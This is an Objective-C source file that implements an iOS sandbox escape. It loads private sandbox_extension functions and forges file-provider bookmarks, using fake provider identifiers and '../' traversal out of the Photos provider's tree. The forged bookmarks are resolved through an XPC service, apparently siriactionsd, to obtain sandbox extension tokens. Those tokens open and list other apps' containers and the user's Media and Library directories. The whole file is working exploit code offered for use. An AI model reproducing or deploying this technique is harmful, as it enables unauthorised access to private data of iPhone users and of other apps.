#import "WQLHotdogToken.h"
#import <dispatch/dispatch.h>
#import "WQLHotdogBplist.h"
#import "WQLHotdogCarrier.h"
#import "WQLHotdogXPC.h"
#import <dlfcn.h>
#import <errno.h>
#import <dirent.h>
#import <string.h>
#import <sys/stat.h>

typedef int64_t (*wqhd_consume_t)(const char *);
typedef int     (*wqhd_release_t)(int64_t);

static wqhd_consume_t gConsume = NULL;
static wqhd_release_t gRelease = NULL;

static void wqt_release_handle(int64_t h)
{
    if (h > 0 && gRelease) gRelease(h);
}

static NSString *const kContainersRoot = @"/private/var/mobile/Containers";
static NSString *const kMediaRoot      = @"/private/var/mobile/Media";
static NSString *const kLibraryRoot    = @"/private/var/mobile/Library";
static NSString *const kMobileRoot     = @"/private/var/mobile";
static NSString *const kPhotosProvider = @"com.apple.mobileslideshow.PhotosFileProvider";
static NSString *const kLocalProvider  = @"com.apple.FileProvider.LocalStorage";
static const uint32_t  kKeyFileProviderID = 0x2070;

static NSString *gLastDetail = @"未探测";
static NSMutableDictionary<NSString *, NSNumber *> *gFailed = nil;
static NSRecursiveLock *gLock = nil;

static const NSTimeInterval kFailureRetry = 6.0;

static NSRecursiveLock *wqt_lock(void)
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gLock = [NSRecursiveLock new];
        gFailed = [NSMutableDictionary new];
    });
    return gLock;
}

static BOOL wqt_load_symbols(void)
{
    static dispatch_once_t once;
    static BOOL ok = NO;
    dispatch_once(&once, ^{
        void *h = dlopen("/usr/lib/libsandbox.dylib", RTLD_LAZY) ?: dlopen(NULL, RTLD_LAZY);
        if (h) {
            gConsume = (wqhd_consume_t)dlsym(h, "sandbox_extension_consume");
            gRelease = (wqhd_release_t)dlsym(h, "sandbox_extension_release");
        }
        ok = (gConsume && gRelease);
    });
    return ok;
}

static NSString *wqt_canon(NSString *path)
{
    NSString *p = (path ?: @"").stringByStandardizingPath;
    if ([p hasPrefix:@"/var/"]) p = [@"/private" stringByAppendingString:p];
    return p;
}

static BOOL wqt_under(NSString *path, NSString *root)
{
    return [path isEqualToString:root] || [path hasPrefix:[root stringByAppendingString:@"/"]];
}

/// Photos 原语的 item：从它自己的树 4 层 ../ 翻出去
static NSString *wqt_photos_item(NSString *c)
{
    if ([c isEqualToString:kMobileRoot]) return @"../../../../..";
    if ([c isEqualToString:kMediaRoot]) return @"../../../../../Media";
    if ([c hasPrefix:[kMediaRoot stringByAppendingString:@"/"]])
        return [@"../../../../../Media" stringByAppendingString:[c substringFromIndex:kMediaRoot.length]];
    if ([c isEqualToString:kLibraryRoot]) return @"../../../../../Library";
    if ([c hasPrefix:[kLibraryRoot stringByAppendingString:@"/"]])
        return [@"../../../../../Library" stringByAppendingString:[c substringFromIndex:kLibraryRoot.length]];
    if ([c isEqualToString:kContainersRoot]) return @"../../../..";
    if ([c hasPrefix:[kContainersRoot stringByAppendingString:@"/"]])
        return [@"../../../../" stringByAppendingString:[c substringFromIndex:kContainersRoot.length + 1]];
    return nil;
}

static BOOL wqt_openable(NSString *path)
{
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC);
    if (fd >= 0) { close(fd); return YES; }
    return errno != EPERM;
}

static int64_t wqt_consume(NSData *scope)
{
    if (!scope.length || !gConsume) return WQLHDStatusNoToken;
    return gConsume(scope.bytes);
}

static BOOL wqt_recently_failed(NSString *path)
{
    NSRecursiveLock *l = wqt_lock();
    [l lock];
    NSNumber *t = gFailed[path];
    BOOL bad = (t && CFAbsoluteTimeGetCurrent() - t.doubleValue < kFailureRetry);
    [l unlock];
    return bad;
}

static void wqt_note_failure(NSString *path)
{
    NSRecursiveLock *l = wqt_lock();
    [l lock];
    gFailed[path] = @(CFAbsoluteTimeGetCurrent());
    [l unlock];
}

static void wqt_set_detail(NSString *detail)
{
    NSRecursiveLock *l = wqt_lock();
    [l lock];
    gLastDetail = detail ?: @"";
    [l unlock];
}

/// 用伪造的 fp 标识签一次
static int64_t wqt_forge(NSString *provider, NSString *item, NSData *carrier, NSString *blob)
{
    if (!carrier.length || !blob.length) return WQLHDStatusNoToken;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, @"", item];
    NSData *forged = [WQLHotdogBplist bookmark:carrier settingKey:kKeyFileProviderID toASCII:fpid];
    if (!forged.length) return WQLHDStatusNoToken;

    NSData *scope = nil;
    NSString *resolved = nil;
    NSString *err = nil;
    if (![WQLHotdogXPC resolveBookmark:forged path:&resolved scope:&scope timeout:3.0 error:&err]) {
        return WQLHDStatusNoToken;
    }
    int64_t h = wqt_consume(scope);
    if (h <= 0) return WQLHDStatusNoToken;
    return h;
}

static unsigned long long wqt_inode_for(NSString *path, int depth);

static int64_t wqt_token_for(NSString *path, int depth);

static unsigned long long wqt_inode_for(NSString *path, int depth)
{
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0 && st.st_ino) return st.st_ino;
    if (depth <= 0) return 0;

    // lstat 被拒：向上一级，授权父目录后 readdir 找 d_ino（最多 3 层，父目录可 stat 故不会递归）
    NSString *parent = path.stringByDeletingLastPathComponent;
    if (!parent.length || [parent isEqualToString:path]) return 0;
    int64_t ph = wqt_token_for(parent, depth - 1);
    if (ph <= 0) return 0;
    DIR *d = opendir(parent.fileSystemRepresentation);
    if (!d) { wqt_release_handle(ph); return 0; }
    unsigned long long ino = 0;
    const char *want = path.lastPathComponent.fileSystemRepresentation;
    struct dirent *e = NULL;
    while ((e = readdir(d))) {
        if (want && strcmp(e->d_name, want) == 0) { ino = e->d_ino; break; }
    }
    closedir(d);
    wqt_release_handle(ph);
    return ino;
}

static int64_t wqt_try_photos(NSString *c, NSData *carrier, NSString *blob)
{
    NSString *item = wqt_photos_item(c);
    if (!item.length) return WQLHDStatusUnsupported;
    int64_t h = wqt_forge(kPhotosProvider, item, carrier, blob);
    if (h > 0 && !wqt_openable(c)) { wqt_release_handle(h); return WQLHDStatusNoOpen; }
    return h;
}

static int64_t wqt_try_fid(NSString *c, NSData *carrier, NSString *blob, int depth)
{
    unsigned long long ino = wqt_inode_for(c, depth);
    if (!ino) return WQLHDStatusNoInode;
    NSString *item = [NSString stringWithFormat:@"fid=%llu", ino];
    int64_t h = wqt_forge(kLocalProvider, item, carrier, blob);
    if (h > 0 && !wqt_openable(c)) { wqt_release_handle(h); return WQLHDStatusNoOpen; }
    return h;
}

static int64_t wqt_try_plain(NSString *c)
{
    NSURL *u = [NSURL fileURLWithPath:c];
    NSData *bm = [u bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil relativeToURL:nil error:NULL];
    if (!bm.length) return WQLHDStatusNoToken;
    NSData *scope = nil;
    NSString *p = nil;
    NSString *err = nil;
    if (![WQLHotdogXPC resolveBookmark:bm path:&p scope:&scope timeout:8.0 error:&err]) return WQLHDStatusNoToken;
    int64_t h = wqt_consume(scope);
    if (h <= 0) return WQLHDStatusNoToken;
    if (!wqt_openable(c)) { wqt_release_handle(h); return WQLHDStatusNoOpen; }
    return h;
}

static int64_t wqt_token_for(NSString *path, int depth)
{
    NSString *c = wqt_canon(path);
    if (!wqt_load_symbols()) return WQLHDStatusNoToken;
    if (![WQLHotdogToken supportsPath:c]) return WQLHDStatusUnsupported;
    if (wqt_recently_failed(c)) return WQLHDStatusNoToken;

    NSString *err = nil;
    if (![WQLHotdogXPC connectWithError:&err]) {
        wqt_set_detail(err ?: @"siriactionsd 不可达");
        wqt_note_failure(c);
        return WQLHDStatusNoService;
    }

    NSData *carrier = nil;
    NSString *blob = nil;
    BOOL hasCarrier = [WQLHotdogCarrier ensureWithBM:&carrier blob:&blob];
    int64_t h = WQLHDStatusNoToken;
    int64_t photosCode = 0, fidCode = 0, plainCode = 0;

    if (hasCarrier) {
        photosCode = h = wqt_try_photos(c, carrier, blob);
        if (h <= 0) fidCode = h = wqt_try_fid(c, carrier, blob, depth);
        // Library 子路径被拒时，用 Library 根的授权代开
        if (h <= 0 && wqt_under(c, kLibraryRoot) && ![c isEqualToString:kLibraryRoot]) {
            int64_t lh = wqt_try_photos(kLibraryRoot, carrier, blob);
            if (lh <= 0) lh = wqt_try_fid(kLibraryRoot, carrier, blob, depth);
            if (lh > 0 && wqt_openable(c)) h = lh;
            else if (lh > 0) wqt_release_handle(lh);
        }
    }
    // 无 carrier 或伪造全败：plain bookmark（iOS 15–17 有效；18+ 容器路径会被拒）
    if (h <= 0) plainCode = h = wqt_try_plain(c);

    if (h > 0) {
        wqt_set_detail([NSString stringWithFormat:@"active（%@）", c.lastPathComponent ?: c]);
        return h;
    }

    wqt_set_detail([NSString stringWithFormat:
                    @"%@：%@（photos=%lld fid=%lld plain=%lld）",
                    hasCarrier ? @"伪造路线被拒" : @"no carrier",
                    c.lastPathComponent ?: c,
                    (long long)photosCode, (long long)fidCode, (long long)plainCode]);
    wqt_note_failure(c);
    return (h < 0 && h >= -105) ? h : WQLHDStatusNoToken;
}

@implementation WQLHotdogToken

+ (BOOL)supportsPath:(NSString *)path
{
    NSString *c = wqt_canon(path);
    if (!c.length) return NO;
    return [c isEqualToString:kMobileRoot] ||
           wqt_under(c, kContainersRoot) ||
           wqt_under(c, kMediaRoot) ||
           wqt_under(c, kLibraryRoot);
}

+ (int64_t)tokenForPath:(NSString *)path detail:(NSString **)detail
{
    int64_t h = wqt_token_for(path, 3);
    if (detail) *detail = gLastDetail;
    return h;
}

+ (NSArray<NSString *> *)listDirectory:(NSString *)path
{
    NSString *c = wqt_canon(path);
    if (![self supportsPath:c]) return nil;

    int64_t h = -1;
    DIR *d = opendir(c.fileSystemRepresentation);
    if (!d) {
        h = [self tokenForPath:c detail:NULL];
        if (h <= 0) return nil;
        d = opendir(c.fileSystemRepresentation);
        if (!d) { wqt_release_handle(h); return nil; }
    }

    NSMutableArray<NSString *> *names = [NSMutableArray array];
    struct dirent *e = NULL;
    int readErr = 0;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        NSString *n = [NSString stringWithUTF8String:e->d_name];
        if (n.length) [names addObject:n];
    }
    if (errno) readErr = errno;
    closedir(d);
    if (h > 0) wqt_release_handle(h);
    if (readErr) return nil;               // 部分结果按失败处理

    NSMutableArray<NSString *> *out = [NSMutableArray arrayWithCapacity:names.count];
    for (NSString *n in names) [out addObject:[c stringByAppendingPathComponent:n]];
    return out;
}

+ (void)releaseHandle:(int64_t)handle
{
    if (handle > 0 && gRelease) gRelease(handle);
}

+ (NSString *)lastDetail { return gLastDetail ?: @""; }

+ (void)reset
{
    NSRecursiveLock *l = wqt_lock();
    [l lock];
    [gFailed removeAllObjects];
    gLastDetail = @"已重置";
    [l unlock];
    [WQLHotdogXPC reset];
}

@end